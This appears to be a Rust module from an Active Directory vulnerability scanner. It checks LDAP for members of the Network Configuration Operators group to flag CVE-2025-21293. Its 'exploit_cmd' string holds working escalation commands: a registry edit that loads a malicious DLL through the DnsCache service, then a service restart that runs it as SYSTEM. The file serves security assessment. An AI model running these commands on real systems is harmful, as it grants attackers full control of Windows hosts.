use super::*;

/// CVE-2025-21293: Active Directory Domain Services Elevation of Privilege.
/// Network Configuration Operators group members can register a DLL as a service
/// via registry manipulation (HKLM\SYSTEM\CurrentControlSet\Services\DnsCache),
/// leading to SYSTEM privileges. CVSS 8.8 / HIGH.
pub(super) async fn check_cve_2025_21293(ctx: &mut CveCheckContext<'_>) -> CveFinding {
    // Query members of Network Configuration Operators group (SID ends in -556)
    let nco_entries = ctx
        .ldap
        .search(
            "(&(objectClass=group)(cn=Network Configuration Operators))",
            vec!["member", "memberOf"],
        )
        .await
        .unwrap_or_default();

    let (member_count, nco_found) = if let Some(entry) = nco_entries.first() {
        let members = crate::ldap::attr_all(entry, "member");
        (members.len(), true)
    } else {
        (0, false)
    };

    let (vuln, note) = if !nco_found {
        (false, "Network Configuration Operators group not found (unusual - may need higher privileges to enumerate)".into())
    } else if member_count > 0 {
        (
            true,
            format!(
                "Network Configuration Operators group has {} member(s) - CVE-2025-21293: \
             members can escalate to SYSTEM via DnsCache service DLL injection \
             (HKLM\\SYSTEM\\CurrentControlSet\\Services\\DnsCache registry abuse). \
             Patch: January 2025 Patch Tuesday.",
                member_count
            ),
        )
    } else {
        (
            false,
            "Network Configuration Operators group is empty - CVE-2025-21293 risk is low".into(),
        )
    };

    CveFinding {
        cve: "CVE-2025-21293",
        name: "AD DS EoP via Network Configuration Operators (DnsCache DLL injection)",
        severity: "HIGH",
        potentially_vulnerable: vuln,
        note,
        exploit_cmd: if vuln {
            Some("# CVE-2025-21293: Escalate from Network Configuration Operators -> SYSTEM\n\
             # 1. Create malicious DLL, register under DnsCache service key\n\
             reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\DnsCache /v ServiceDll /t REG_EXPAND_SZ /d C:\\\\evil.dll /f\n\
             # 2. Restart DnsCache service -> DLL loaded as SYSTEM\n\
             sc stop dnscache && sc start dnscache\n\
             # Reference: https://picussecurity.com/resource/blog/microsoft-active-directory-domain-services-cve-2025-21293-vulnerability-explained\n\
             # Mitigation: Remove unnecessary members from Network Configuration Operators\n\
             net localgroup \"Network Configuration Operators\" /domain  # enumerate members".to_string())
        } else {
            None
        },
        confidence: "POSSIBLE",
    }
}
